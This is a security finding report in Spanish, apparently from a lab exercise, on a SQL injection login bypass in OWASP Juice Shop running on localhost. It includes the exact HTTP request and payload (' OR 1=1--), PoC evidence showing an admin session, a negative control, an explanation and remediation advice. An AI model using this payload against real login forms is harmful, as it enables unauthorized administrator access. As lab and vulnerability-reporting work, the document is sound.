---
type: finding
target: juice-shop
slug: 01-sqli-login
class: sqli
owasp: A03:2021 Injection
challenge: Login Admin
severity: Critical
status: valid
created: 2026-12-22
---

# Bypass de autenticación por SQLi en el login

## Resumen
El campo `email` se concatena en `SELECT * FROM Users WHERE email = '...' AND password = '...'`. Al cerrar la comilla y comentar el resto se anula la comprobación de contraseña.

## Ubicación
- **Endpoint:** `POST /rest/user/login`
- **Parámetro / campo:** email
- **Precondición:** ninguna

## Pasos de reproducción
Con Juice Shop v20.5.0 en `http://localhost:3000`:
```bash
bash Projects/juice-shop/findings/poc/01-sqli-login.sh
```

Petición clave:
```http
POST /rest/user/login HTTP/1.1
Host: localhost:3000
Content-Type: application/json

{"email":"' OR 1=1--","password":"x"}
```

**Payload:**
```text
' OR 1=1--
```

## Evidencia
Salida real de la PoC (`evidencia/01-sqli-login.txt`):
```text
CONTROL ' OR 1=2-- -> 401
ATAQUE  ' OR 1=1-- -> 200
SESION  id=1 email=admin@juice-sh.op role=admin
RETO Login Admin: RESUELTO
```
- **Caido:** petición 447, registrada en la pestaña Findings.
- Al reproducirlo con `PROXY`, filtra tus peticiones con `req.raw.cont:"wapt-01"`.

## Impacto
Cualquier visitante obtiene una sesión de administrador sin conocer credenciales.

## Qué no funciona
- `' OR 1=2--` devuelve 401: la condición SQL decide el resultado.
- El campo `password` no es inyectable: el código calcula su MD5 (`routes/login.ts`) antes de concatenarlo.

## Por qué funciona
La base de datos no distingue datos de instrucciones. La comilla termina el texto y `--` descarta lo que sigue. `1=1` hace cierta la condición para todas las filas y la app usa la primera: el administrador.

## Remediación
Consultas parametrizadas (`replacements` o `bind` de Sequelize). Hash de contraseñas con Argon2 o bcrypt.

## Validación
VERDICT: VALID
SEVERITY: Critical
CONFIDENCE: high
REASONING: Reproducido por el revisor con peticiones propias y control negativo.
